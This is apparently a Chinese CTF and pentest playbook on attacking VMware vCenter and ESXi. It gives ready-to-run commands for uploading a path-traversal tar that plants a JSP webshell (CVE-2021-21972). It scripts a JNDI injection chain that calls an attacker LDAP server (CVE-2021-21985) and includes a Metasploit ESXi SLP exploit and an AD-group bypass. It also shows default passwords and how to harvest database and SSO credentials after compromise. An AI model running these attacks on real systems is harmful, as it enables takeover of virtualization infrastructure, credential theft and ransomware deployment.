---
title: vCenter 与 ESXi 虚拟化面：vROPS 上传写、h5-vsan JNDI 与 /sdk 匿名枚举
categories: ["web"]
topics: ["vCenter vROPS uploadova", "CVE-2021-21985 JNDI", "ESXi OpenSLP", "CVE-2024-37085 AD 绕过", "vSphere SOAP /sdk", "datastore 取证"]
signals: ["/ui/ vSphere 登录页", "VMware vSphere 页脚", "/sdk RetrieveServiceContent", "5480 vami", "uploadova", "h5-vsan/rest/proxy"]
load_when: 目标出现 vSphere/vCenter 登录页、/sdk 返回 ServiceContent、5480 vami 或 /ui/vropspluginui 可访问时加载
---

# vCenter 与 ESXi 虚拟化面：vROPS 上传写、h5-vsan JNDI 与 /sdk 匿名枚举

> **适用版本**：vCenter Server 6.5–8.0（vROPS/uploadova 删于 7.0u2 之后，h5-vsan 修于 6.5/6.7/7.0 的 2021-05-25 补丁）；ESXi 6.5–8.0
> **最后更新**：2026-12-06
> **覆盖**：指纹与版本判定、CVE-2021-21972 任意文件写、CVE-2021-21985 未授权 JNDI、CVE-2023-34048 DCERPC、CVE-2023-20867、ESXi CVE-2021-21974、CVE-2024-37085、/sdk SOAP 枚举与 datastore 取 flag
> **参考**：见文末「参考来源」；CVE-2023-20867 的方向与坊间说法相反，正文已按 NVD 原文修正

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

三条独立的面：**管理 UI（443 `/ui/`）**、**SOAP API（443 `/sdk`）**、**设备管理（5480 vami、SSH 22、ESXi 的 427 SLP）**。CTF 里给的多是 UI 面板，要先判断是 vCenter（有 `/sdk`、多客户端在 443）还是单机 ESXi（`/ui` 重定向到 `/#/login`，5480 是 VAMI）。

第一信号：
1. 页面 `<title>vSphere Web Client`、`VMware vSphere` 页脚、`/ui/` 302 到 `/ui/#/login`。
2. `/sdk` 对 `RetrieveServiceContent` 返回 `about`（**匿名即可**），`fullName` 含 `VMware vCenter Server 7.0.3 build-...`。
3. `https://T:5480/` 返回 VAMI 登录页（vCenter Server Appliance Management）。
4. ESXi 特有：`/ui/#/login` 页脚 `VMware ESXi 7.0.3`；427 端口开放（SLP）；902 端口开放（authd/vpxa）。

```bash
T=10.0.0.10
for p in 22 80 443 427 902 903 5480 8443 9443; do timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p"; done
curl -sk -i "https://$T/ui/" | head -20
curl -sk "https://$T/sdk" -H 'Content-Type: text/xml' --data @- <<'X' | head -c 800
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><soapenv:Body><RetrieveServiceContent xmlns="urn:vim25"><_this type="ServiceInstance">ServiceInstance</_this></RetrieveServiceContent></soapenv:Body></soapenv:Envelope>
X
curl -sk -o /dev/null -w '%{http_code}\n' "https://$T/ui/vropspluginui/rest/services/uploadova"
curl -sk -o /dev/null -w '%{http_code}\n' -X POST "https://$T/ui/h5-vsan/rest/proxy/service/&vsanProviderUtils_setVmodlHelper/setTargetObject"
```

| 现象 | 推断 |
| --- | --- |
| `/sdk` 返回含 `fullName` 的 `about` | SOAP 面正常，可匿名做版本判定，接着试匿名 `Login` 与 `RetrieveProperties` |
| `uploadova` 200/405 且 UI 是 6.5–7.0u1 | CVE-2021-21972 大概率可打，直接上传 tar 写 JSP |
| `uploadova` 404 | 目标已升级（7.0u2+ 移除 vROPS 插件）或非 vCenter |
| `h5-vsan` 路径 200 且 body 含 `data`/`error` JSON | CVE-2021-21985 可达，准备 JNDI gadget |
| 5480 可登且默认 `root/vmware` 或 `root/<自定义>` 可进 | 设备层直接 shell，不必打 RCE |

## 核心知识点

### 1. `/sdk` 是一个不需要登录的 SOAP 入口

vSphere API 的第一步 `RetrieveServiceContent` **允许匿名**——客户端必须先拿到 `ServiceContent` 才知道 `sessionManager`、`rootFolder` 等 moRef 的位置。这意味着：

```
POST /sdk  RetrieveServiceContent(ServiceInstance)
   → about: fullName="VMware vCenter Server 7.0.3 build-19480866"   # 版本判定
   → sessionManager: "SessionManager"
POST /sdk  Login(SessionManager, user, pass)
   → 响应头 vmware-cnx-ids / 会话 cookie                              # 之后才带凭据
```

所以"`/sdk` 返回 JSON/XML 且含 `about`"**不等于**已登录成功，很多扫描器就误报在这里。真正的匿名判定是：不带 `Login`、直接发 `RetrievePropertiesEx` 从 `rootFolder` 拉 `Datacenter`——能拉全量说明未授权，报 `NoAuthenticatedSession`/`NotAuthenticated` 才是正常。

`about.version`/`fullName` 与 `apiVersion` 决定候选 CVE，比页面页脚准。

### 2. CVE-2021-21972：vROPS 上传 tar，条目名不过滤 → 任意路径写

vCenter 的 vROPS 插件在 `/ui/vropspluginui/rest/services/uploadova` 暴露了一个 **未授权** 的 OVA 上传接口，multipart 字段名 `uploadFile`。服务端把上传物当 tar 解到 `/tmp/unicorn_ova_dir`，**条目名直接拼接到目标目录**，`../` 未被规范化，于是可以写到任意路径。

Windows vCenter（更常见）落点：`C:\ProgramData\VMware\vCenterServer\data\perfcharts\tc-instance\webapps\statsreport\` 是 Tomcat 的可执行 webapp，写进去一个 `.jsp` 即 webshell，且 Tomcat 以 **SYSTEM** 运行 → 直接最高权限。

```bash
# 1) 打 tar：条目名带 ../ 穿越到 statsreport
python3 evilarc.py shell.jsp -o exp.tar -p ../../../../ProgramData/VMware/vCenterServer/data/perfcharts/tc-instance/webapps/statsreport -d 6
# 2) 上传
curl -sk -X POST "https://$T/ui/vropspluginui/rest/services/uploadova" -F "uploadFile=@exp.tar"
# 3) 访问
curl -sk "https://$T/statsreport/shell.jsp?cmd=id"
```

Linux vCenter（VCSA）没有同等的"可写 + 可执行"目录组合，常见替代是利用同一路径写 `home/vsphere-ui/.ssh/authorized_keys` 再 SSH 登录。受影响：6.5/6.7/7.0 的 2021-02-23 前版本；同批还有 **CVE-2021-21973**（同一插件下的 SSRF），可先打 SSRF 摸内网再打 21972。

### 3. CVE-2021-21985：h5-vsan 少挂一个过滤器，`&` 前缀直通任意 Bean 方法

vCenter 的 vSAN 健康检查插件由 `h5-vsan-context.jar` 提供 `/rest/*` 端点，其 `web.xml` 只挂了 `SessionManagementFilter`，**漏挂 `AuthenticationFilter`**（修复版新增 `com.vmware.vsan.client.services.AuthenticationFilter` 并映射 `/rest/*`）。于是 `/ui/h5-vsan/rest/proxy/service/<bean>_<method>` 未授权可达。

`ProxygenController` 的实现是用 `Class.forName` 拿类、`beanFactory.getBean` 取实例、`method.invoke` 调用——典型的反射分发器。以 `&` 开头的服务名会返回 **MethodInvokingFactoryBean 原始类**，攻击者可以分三步设置"目标对象 + 目标方法"，最后 `invoke`，把调用推到 `javax.naming.InitialContext.doLookup`，形成 **JNDI 注入**（配 rogue-jndi / LDAP 回连打 JNDI）。

```http
POST /ui/h5-vsan/rest/proxy/service/&vsanProviderUtils_setVmodlHelper/setTargetObject
{"methodInput":[{"type":"javax.naming.InitialContext","value":{}}]}

POST /ui/h5-vsan/rest/proxy/service/&vsanProviderUtils_setVmodlHelper/setTargetMethod
{"methodInput":[{"type":"java.lang.String","value":"doLookup"}]}

POST /ui/h5-vsan/rest/proxy/service/&vsanProviderUtils_setVmodlHelper/invoke
{"methodInput":[{"type":"java.lang.String","value":"ldap://YOUR_IP:1389/Exploit"}]}
```

受影响 6.5/6.7/7.0 的 2021-05-25 前版本（VMSA-2021-0010）。**要点**：目标 JDK 版本决定 JNDI 能否直接走 LDAP（高版本 JDK 有 `com.sun.jndi.ldap.object.trustURLCodebase` 限制），低版本 vCenter 常自带老 JDK，是它好打的原因。

### 4. CVE-2023-34048 与 CVE-2023-20867：两个常被说反的点

- **CVE-2023-34048**：NVD 描述为 vCenter Server 的 **DCERPC 协议实现存在越界写**，网络可达即可触发，可导致 RCE，CVSS 9.8；vCenter 与 ESXi 均受影响（VMSA-2023-0023）。它是**未认证**的内存破坏，不是 web 层漏洞——CTF 里几乎不会考，但资产测绘时要把 443 上的 vpxd 记入"高危未修"。
- **CVE-2023-20867**：NVD 的实际描述是「**完全被攻陷的 ESXi 主机**可迫使 VMware Tools 在 host→guest 操作中认证失败」，影响 guest 的机密性/完整性。**这不是 guest→host 提权**，方向与坊间传言相反；写报告时别把它当"逃逸"。

### 5. ESXi 侧两个 CVE

- **CVE-2021-21974**：OpenSLP 服务（**427/UDP+TCP**）堆溢出，未认证 RCE。受影响：7.0 早于 `ESXi70U1c-17325551`、6.7 早于 `ESXi670-202102401-SG`、6.5 早于 `ESXi650-202102101-SG`。前提是 SLP 开启（ESXi 默认开）。
- **CVE-2024-37085**：ESXi 的 AD 集成认证绕过，CVSS 6.8。默认配置下 ESXi 信任 AD 中的特定组（微软博文示例为 `ESX Admins`，Broadcom KB 390063 说明组名可配置），**具备 AD 域内足够权限**的攻击者新建/加入该组即可获得 ESXi 完全管理权。微软 2024-07-29 记录了勒索软件利用它做批量加密；删组后仍可重建，属于持久化点。

### 6. 凭据与文件落点

| 位置 | 内容 |
| --- | --- |
| `/etc/vmware-vpx/vpxd.cfg` | vpxd 主配置，含 SSO/DB 连接信息 |
| `/etc/vmware-vpx/vcdb.properties` | **vPostgres 数据库密码**（明文），可直连读所有虚拟机元数据 |
| `/etc/vmware-vpx/ssl/` | vCenter 服务证书与私钥 |
| `/usr/lib/vmware-vmafd/bin/dir-cli` | SSO 域内账号枚举/改密（配合 5480 shell） |
| ESXi：`/etc/shadow`、`/etc/vmware/hostd/config.xml` | 本地账号 hash、hostd 配置 |

### 7. "给了面板"时的合法取 flag 路径

拿到任意一组凭据（哪怕只读）后，优先级从高到低：

1. **Datastore 浏览/下载**：`https://T/folder?dcPath=<datacenter>&dsName=<datastore>` 列出目录，直接 GET `.vmdk`/`.ova`/`.vmx` 或 flag 文件；SOAP 侧对应 `SearchDatastoreSubFolders` + `HttpNfcLease`。
2. **快照/虚拟磁盘**：`govc snapshot.tree`、`govc device.ls -vm <vm>` 找挂载的 ISO/软盘（CTF 常把 flag 放 ISO 或第二块盘）。
3. **`/folder` 与 Content Library**：`/ui/app/content-library` 里常有上传的 OVF 包，内含脚本与密钥。

## 攻击链与解题流程

### Step 1 版本判定（不登录）

**目的**：用匿名 SOAP 拿到精确版本，决定打 uploadova 还是 h5-vsan。

**命令**：

```bash
curl -sk "https://$T/sdk" -H 'Content-Type: text/xml' --data @/tmp/rsc.xml | grep -Eo '<fullName>[^<]+|<version>[^<]+|<apiVersion>[^<]+'
curl -sk -i "https://$T/ui/" | grep -iE 'location|vsphere'
curl -sk -o /dev/null -w 'uploadova=%{http_code}\n' "https://$T/ui/vropspluginui/rest/services/uploadova"
```

**失败分支**：
- `/sdk` 405：只允许 POST，别用 GET 判定。
- `fullName` 显示 `VMware ESXi`：这是单机版，转 427/5480 路线。
- 全部 404：可能只有 `/ui` 的 SPA 静态页（mock），改用页面路由与 JS 里的 API 路径。

### Step 2 打 CVE-2021-21972 写 JSP

**目的**：在 Windows vCenter 上获得 SYSTEM 权限 webshell。

**命令**：

```bash
python3 evilarc.py shell.jsp -o /tmp/exp.tar -p ../../../../ProgramData/VMware/vCenterServer/data/perfcharts/tc-instance/webapps/statsreport -d 6
curl -sk -X POST "https://$T/ui/vropspluginui/rest/services/uploadova" -F "uploadFile=@/tmp/exp.tar" -w '\n%{http_code}\n'
curl -sk "https://$T/statsreport/shell.jsp?cmd=whoami"
```

**失败分支**：
- 上传 200 但 JSP 404：穿越层数不对（`-d` 改 5/7），或 `statsreport` 目录名随版本变化。
- 上传 401/403：目标已打补丁，转 Step 3。
- Linux VCSA：改上传 `home/vsphere-ui/.ssh/authorized_keys`，然后 `ssh vsphere-ui@T`。

### Step 3 打 CVE-2021-21985 走 JNDI

**目的**：uploadova 已删（7.0u2+）但 h5-vsan 未修（2021-05 补丁前）时，用反射分发器触发 JNDI 外带。

**命令**：

```bash
# 攻击端起 LDAP 回连
java -jar rogue-jndi.jar -n 10.0.0.5 -c 'id' -l 1389
# 三步设置 → invoke
S="https://$T/ui/h5-vsan/rest/proxy/service/&vsanProviderUtils_setVmodlHelper"
curl -sk -X POST "$S/setTargetObject" -H 'Content-Type: application/json' -d '{"methodInput":[{"type":"javax.naming.InitialContext","value":{}}]}'
curl -sk -X POST "$S/setTargetMethod" -H 'Content-Type: application/json' -d '{"methodInput":[{"type":"java.lang.String","value":"doLookup"}]}'
curl -sk -X POST "$S/invoke" -H 'Content-Type: application/json' -d '{"methodInput":[{"type":"java.lang.String","value":"ldap://10.0.0.5:1389/Exploit"}]}'
```

**失败分支**：
- `setTargetObject` 回 401/`AuthenticationFilter`：已修复，别再耗时。
- invoke 回 500 且无回连：JDK 版本过高拒绝 LDAP codebase，改 `LDAP+本地 gadget` 或换 `setTargetMethod` 指向 `lookup` 的其他类。
- 完全无网络外连（CTF 常隔离）：放弃 JNDI，回 Step 4 找凭据。

### Step 4 合法凭据 + datastore 取 flag

**目的**：不吃 RCE 的苦，用面板/默认口令直接读数据面文件。

**命令**：

```bash
govc env -u 'https://T' -k -u 'administrator@vsphere.local:Password123!'
govc ls / ; govc datastore.ls -ds datastore1 -R / | head -50
govc datastore.download -ds datastore1 "flag.txt" /tmp/flag.txt && cat /tmp/flag.txt
govc snapshot.tree -vm '/DC0/vm/web01'
```

**失败分支**：
- 登录 `Cannot complete login due to an incorrect user name or password`：SSO 域错误，试 `root`、`admin@vsphere.local`、`<hostname>/administrator`。
- `govc` 报证书错误：加 `-k`。
- datastore 无 flag：查 `govc device.ls -vm` 的 cdrom/iso，flag 常在 ISO 或 `.vmx` 注释里。

### Step 5 ESXi 侧入口

**目的**：目标是单机 ESXi 时，走 SLP 溢出或 AD 组绕过。

**命令**：

```bash
nmap -sU -p 427 $T                     # SLP 是否开放
msfconsole -q -x 'use exploit/linux/misc/vmware_esxi_slp_rce; set RHOSTS '"$T"'; run'
# AD 绕过（需域内权限）
# 1) 在域中新建组 ESX Admins 并把自己加入；2) 用域账号登录 ESXi 的 /ui
```

**失败分支**：
- 427 关闭：SLP 被禁，只能走 web/SSH。
- ESXi 未加入 AD（`/ui` 登录页无 "Use Windows session authentication"）：CVE-2024-37085 不适用。
- MSF 模块版本不匹配：直接用 `python` 版 PoC 打 OpenSLP。

### Step 6 落地后读配置拿凭据

**目的**：从 vpxd 配置拿 DB 密码与 SSO 信息，形成横向。

**命令**：

```bash
cat /etc/vmware-vpx/vcdb.properties          # vc 库密码
grep -E 'password|user|url' /etc/vmware-vpx/vpxd.cfg | head
ls -l /etc/vmware/ssl/ /etc/vmware-vpx/ssl/
psql -h localhost -U vc -d VCDB -c 'select name,ip_address from vpx_vm'   # 用上一步密码
```

**失败分支**：
- `psql` 无客户端：用 `/opt/vmware/vpostgres/*/bin/psql`。
- 权限不足：JSP 已在 SYSTEM 下，改用 `cmd /c type` 读文件。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| uploadova 直写 JSP | Windows vCenter，2021-02 前 | tar 条目名带 `../` 到 `statsreport` |
| uploadova 写 authorized_keys | Linux VCSA | 目标 `home/vsphere-ui/.ssh/authorized_keys`，SSH 登录 |
| h5-vsan 反射链 | 2021-05 补丁前 | `&` 前缀 + setTargetObject/setTargetMethod/invoke |
| h5-vsan 换 gadget | JDK 高版本拒 LDAP | 改 `setTargetMethod` 到 `lookup`/`newInstance` 等其它 sink |
| 5480 VAMI 默认口令 | 设备从未改密 | `root/vmware`（旧版默认）或 `root/<出厂密码>` |
| `/sdk` 匿名枚举 | 任意版本 | `RetrieveServiceContent` 可见；`RetrievePropertiesEx` 才是未授权判定 |
| datastore 遍历 | 有任意有效凭据 | `/folder?dcPath=&dsName=` 列目录下载 |
| ESXi AD 组绕过 | ESXi 加入 AD 且默认信任组 | 建 `ESX Admins` 组并加入自己，删组可重建 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| govc | ≥0.30 | vSphere 命令行：ls/datastore/snapshot | `-k` 跳过证书校验，`GOVC_URL` 传凭据 |
| pyvmomi | ≥8.0 | Python 调 SOAP | 与 govc 同源，适合自动化 |
| curl | ≥7.68 | `/sdk` 手工 SOAP 与 uploadova 上传 | 注意 `Content-Type: text/xml` |
| evilarc | 最新 | 打穿越 tar | `-p` 目标路径、`-d` 层数 |
| rogue-jndi | 最新 | CVE-2021-21985 的 LDAP 回连 | 需 JDK 8 环境 |
| nmap | ≥7.9 | 427/902/5480 探测 | `-sU -p 427` 判 SLP |

**脚本 1：匿名 SOAP 指纹 + 未授权判定**

```python
#!/usr/bin/env python3
"""vCenter SOAP 只读探测：python3 vc_probe.py 10.0.0.10"""
import sys, re, urllib3, requests
urllib3.disable_warnings()
H = sys.argv[1]
U = f"https://{H}/sdk"
ENV = ('<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" '
       'xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><soapenv:Body>%s</soapenv:Body></soapenv:Envelope>')
RSC = '<RetrieveServiceContent xmlns="urn:vim25"><_this type="ServiceInstance">ServiceInstance</_this></RetrieveServiceContent>'

r = requests.post(U, data=ENV % RSC, verify=False, timeout=10,
                  headers={"Content-Type": "text/xml", "SOAPAction": "urn:vim25/6.7"})
print("[status]", r.status_code, "len", len(r.text))
for tag in ("fullName", "version", "apiVersion", "osType"):
    m = re.search(rf"<{tag}>([^<]+)</{tag}>", r.text)
    if m:
        print(f"  {tag} = {m.group(1)}")
if "ServiceContent" not in r.text:
    print("[!] 非 vSphere SOAP 端点（可能是 mock 或前置代理）")
    sys.exit(0)
print("[*] 匿名 RetrieveServiceContent 成功，这是所有 vSphere API 的第一步（不代表未授权 RCE）")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| JNDI 外连被隔离 | 请求 500 但攻击机无回连 | 先测目标能否回连 1389/1099，再换本地 gadget 直打 |
| SSO 账号格式错误 | `Cannot complete login` | 用 UPN `administrator@vsphere.local`，不是 `vsphere.local\administrator` |
| 把匿名 `RetrieveServiceContent` 当未授权 | 报告"vCenter 未授权访问"被驳回 | 再发 `RetrievePropertiesEx`，看是否 `NotAuthenticated` |
| 在 Linux VCSA 上硬打 JSP 落点 | 上传成功但无 webshell | 换 authorized_keys 路线 |
| 穿越层数算错 | tar 落到 `/tmp` 而非 webapps | 用 `-d` 逐层试，或先上传探针文件再找 |
| 把 CVE-2023-20867 当逃逸 | 结论方向错 | 按 NVD 原文：host→guest，需先攻陷 ESXi |
| 把 CVE-2023-34048 当 web 洞 | 在 443 上找不到入口 | 它是 DCERPC，需 nmap/专用 PoC |
| h5-vsan 路径少了 `&` 前缀 | 返回 400/空 JSON | 路径必须是 `&vsanProviderUtils_...` |
| ESXi 误判为 vCenter | 找 `/sdk` 找不到多 client | 看 `fullName` 是否 `VMware ESXi` |

## 进阶方向

- **vSphere API 全量测绘**：`RetrievePropertiesEx` 配合 `PropertyCollector` 一次性拉全部 VM/Host/Network，比 UI 翻页快，也是判断"只读凭据能看多少"的方法。
- **vmdk 离线取证**：下载 `-flat.vmdk` 后用 `vmware-mount`/`qemu-nbd` 挂载，找 `.bash_history`、`.ssh`、`/var/lib/docker`——比在 guest 里翻文件完整。
- **DCERPC 面的资产盘点**：CVE-2023-34048 提醒 vpxd 的 RPC 面独立于 web，nmap 服务识别时要区分 443 上的 vpxd 与反向代理。
- **AD 组绕过的一般化**：CVE-2024-37085 的形态是"设备默认信任某外部组名"，同类思路可推广到其它集成了 AD 的运维设备（备份/存储/工控网关）。

## 参考来源

1. PT SWARM：Unauthenticated RCE in VMware vCenter（CVE-2021-21972 上传路径与 statsreport 落点、21973 SSRF） — https://ptswarm.com/blog/unauth-rce-vmware/ （访问于 2026-12-06）
2. y4y：Learning JNDI Injection from CVE-2021-21985（h5-vsan 过滤器缺失、ProxygenController 反射链、`&` 前缀） — https://www.y4y.space/2021/06/04/learning-jndi-injection-from-cve-2021-21985/ （访问于 2026-12-06）
3. NVD：CVE-2021-21985 记录（CVSS 9.8，VMSA-2021-0010 引用） — https://nvd.nist.gov/vuln/detail/CVE-2021-21985 （访问于 2026-12-06）
4. NVD：CVE-2023-34048 记录（DCERPC 越界写，CVSS 9.8） — https://nvd.nist.gov/vuln/detail/CVE-2023-34048 （访问于 2026-12-06）
5. NVD：CVE-2023-20867 记录（"compromised ESXi host" 方向说明） — https://nvd.nist.gov/vuln/detail/CVE-2023-20867 （访问于 2026-12-06）
6. Microsoft Security Blog：Ransomware operators exploit ESXi hypervisor vulnerability for mass encryption（CVE-2024-37085 与 `ESX Admins` 组） — https://www.microsoft.com/en-us/security/blog/2024/07/29/ransomware-operators-exploit-esxi-hypervisor-vulnerability-for-mass-encryption/ （访问于 2026-12-06）
7. The Zero Day Initiative：CVE-2020-3992 & CVE-2021-21974 Pre-Auth RCE in VMware ESXi（OpenSLP 细节与影响版本） — https://www.thezdi.com/blog/2021/3/1/cve-2020-3992-amp-cve-2021-21974-pre-auth-remote-code-execution-in-vmware-esxi （访问于 2026-12-06）
